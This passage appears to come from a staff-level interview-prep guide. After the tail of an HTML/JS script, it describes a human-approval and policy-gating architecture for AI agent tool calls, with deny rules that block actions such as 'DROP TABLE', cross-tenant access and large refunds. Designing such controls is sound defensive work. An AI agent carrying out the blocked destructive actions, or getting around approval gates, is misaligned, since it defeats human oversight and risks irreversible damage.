          setControlsAvailable(false);
          render(exactStep, false);
          root.dataset.frame = 'step';
          root.dataset.motionState = 'test';
          status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
        } else if (root.dataset.motionMode === 'reveal') {
          setControlsAvailable(true);
          render(0, false);
          play(false, false);
        } else {
          pause(false);
          setControlsAvailable(true);
          render(0, false);
          status.textContent = `Ready · step 0 of ${count}`;
        }
        root.classList.add('motion-ready');
      });
    })();
  </script>
</body>
</html>
```

### 4. Staff Deep-Dives

1. **Four-Tier Policy-as-Code Classification (`ALLOW` / `AUTO` / `ASK` / `DENY`)**:
   - Every tool registers a JSON Schema (`strict: true`), mutability class (`READ_ONLY`, `REVERSIBLE_WRITE`, `IRREVERSIBLE_WRITE`), and domain validator (e.g., SQL AST parser, refund USD threshold).
   - Deterministic Cedar/OPA rules evaluate `(caller_identity, agent_id, workspace_id, tool_name, parsed_ast_attributes)`:
     - `DENY`: Hard violations (cross-tenant IDs, `DROP TABLE`, refund > USD 10,000) return `tool_result(is_error=true)` immediately so the model self-corrects or aborts.
     - `ALLOW`: Safe reads execute synchronously in $<10\text{ ms}$.
     - `AUTO`: Medium-risk actions scored by a deterministic heuristic + isolated classifier; uncertain verdicts escalate automatically to `ASK`.
     - `ASK`: Suspends workflow durably for human sign-off.
2. **Preserving Parallel Tool-Call Semantics Across Suspension**:
   - Frontier models frequently emit **multiple `tool_use` blocks in one assistant turn** (e.g., `fetch_order_details` + `issue_stripe_refund`). Anthropic's Messages API requires **all `tool_result` blocks for that turn to be returned together in a single `user` message**—splitting them corrupts conversation structure and degrades future parallel tool calling.
   - Our orchestrator executes `ALLOW` tools immediately, stores their completed `tool_result` payloads in the PostgreSQL checkpoint row alongside pending `ASK` tool IDs, **terminates the worker task**, and only resumes the next LLM API request once *every* pending `tool_use_id` in the batch resolves (`APPROVED` -> executed result, `REJECTED` -> `tool_result` with `is_error: true` and human rejection feedback).
3. **Cryptographic TOCTOU, Confused-Deputy & Expiry Defense**:
   - When pausing, compute `approval_digest = HMAC_SHA256(secret, canonical_json(tool_name, args, workspace_id, target_resource_etag))`.
   - At the moment the human clicks **Approve** (hours later), re-verify three invariants inside a serializable DB transaction:
     1. **Digest Match**: The payload about to run matches byte-for-byte what was rendered in the Studio/Slack diff card.
     2. **Freshness (`expected_etag`)**: The underlying target resource has not been concurrently modified since the diff was generated.
     3. **Dual-Identity Authorization**: Re-evaluate IdP permissions *right now* (in case the requester or approver had access revoked during the 4-hour wait, and enforce Separation of Duties `approver_id != requester_id` for critical production mutations).
4. **End-to-End Idempotency & Timeout Reconciliation**:
   - Network timeouts between Tool Executor and Stripe/ERP leave side effects ambiguous. Derive a deterministic key `Idempotency-Key = UUIDv5(namespace, run_id + ":" + tool_use_id)` persisted *before* outbound dispatch. Retries after worker crashes pass the exact same key, guaranteeing at-most-once external mutation.

### 5. Key Trade-Offs
| Decision | Chosen Approach | Rejected Alternative | Why It Wins at Staff Bar |
| :--- | :--- | :--- | :--- |
| **Suspension Model** | **Checkpoint to Postgres + release compute worker** | Long-polling `await asyncio.Event()` in pod RAM | Pod restarts during deploys wipe in-RAM waits and waste thousands of dollars holding memory for hours |
| **Rejection Handling** | **Return `tool_result(is_error=true, reason=human_note)`** | Hard-crashing the entire agent session | Lets the agent adapt gracefully to human feedback (e.g., *"Use staging namespace instead of prod"*) |
| **Tool Discovery at Scale** | **Server-side BM25/Regex `tool_search` with `defer_loading: true`** | Stuffing all 500 tool schemas into every prompt | 500 schemas consume ~75,000 tokens per turn and degrade tool-selection accuracy; `defer_loading` cuts prompt overhead by >90% |

---

### Continue to Module 03
Proceed to [03-STAFF-BEHAVIORAL-AND-COMPENSATION-NEGOTIATION.md](03-STAFF-BEHAVIORAL-AND-COMPENSATION-NEGOTIATION.md) for your complete Staff+ Behavioral Story Matrix and 2027 Offer Negotiation Playbook.
